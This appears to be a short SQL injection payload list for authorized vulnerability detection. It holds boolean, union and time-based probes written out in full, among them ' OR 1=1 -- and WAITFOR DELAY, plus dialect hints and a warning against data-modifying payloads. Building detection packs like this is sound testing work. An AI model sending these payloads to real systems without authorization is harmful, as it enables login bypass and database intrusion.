# SQL Injection Payloads

Detection and confirmation only. Favor the least invasive payload that produces
a reliable signal, and stop once the class is confirmed.

## Boolean / error probes

```
'
''
`
')
"))
' OR '1'='1
' AND '1'='2
') OR ('1'='1
' OR 1=1 --
```

## Union probes

Match the column count before using union, then locate reflected columns.

```
' ORDER BY 1 --
' ORDER BY 2 --
' UNION SELECT NULL --
' UNION SELECT NULL, NULL --
```

## Time-based probes

Use absolute delays and compare against the baseline to avoid false positives.

```
' OR SLEEP(5) --
'; WAITFOR DELAY '0:0:5' --
' OR pg_sleep(5) --
```

## Dialect hints

- MySQL / MariaDB: `SLEEP`, `IF()`, backtick identifiers.
- PostgreSQL: `pg_sleep`, `CAST`, `||` concatenation.
- Microsoft SQL Server: `WAITFOR DELAY`, `@@version`.
- Oracle: `DBMS_LOCK.SLEEP`, `dual` table.

## Notes

- URL-encode payloads and confirm the encoding matches the injection context.
- Prefer `CAST(:param AS type)` semantics when replaying through application
  layers; do not assume string interpolation.
- Never leave data-modifying payloads (`DROP`, `UPDATE`, stacked statements) in
  a run; this pack is for detection and confirmation.
